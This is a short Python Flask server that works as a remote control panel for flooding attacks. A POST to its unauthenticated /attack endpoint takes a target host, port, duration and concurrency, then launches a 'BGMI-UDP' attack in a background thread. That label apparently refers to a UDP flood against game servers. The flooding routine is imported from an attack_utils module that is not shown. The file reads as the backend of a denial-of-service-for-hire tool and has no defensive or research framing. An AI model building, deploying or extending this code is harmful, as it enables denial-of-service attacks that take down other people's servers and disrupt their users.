from flask import Flask, request, jsonify
import threading
import uuid
from attack_utils import launch_attack

app = Flask(__name__)

@app.route('/attack', methods=['POST'])
def handle_attack():
    data = request.get_json()
    if not data:
        return jsonify({"error": "Invalid JSON"}), 400

    target = data.get('target')
    port = data.get('port')
    duration = data.get('duration')
    method = data.get('method', 'BGMI')   # not used, but kept
    concurrent = data.get('concurrent', 1)

    if not all([target, port, duration]):
        return jsonify({"error": "Missing target, port, or duration"}), 400

    # Start attack in background
    threading.Thread(
        target=launch_attack,
        args=(target, port, duration, method, concurrent),
        daemon=True
    ).start()

    return jsonify({
        "status": "success",
        "message": "BGMI attack launched",
        "attack_id": str(uuid.uuid4())[:8],
        "target": target,
        "port": port,
        "duration": duration,
        "method": "BGMI-UDP",
        "concurrent": concurrent
    }), 200

@app.route('/health', methods=['GET'])
def health():
    return jsonify({"status": "ok"}), 200

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False, threaded=True)
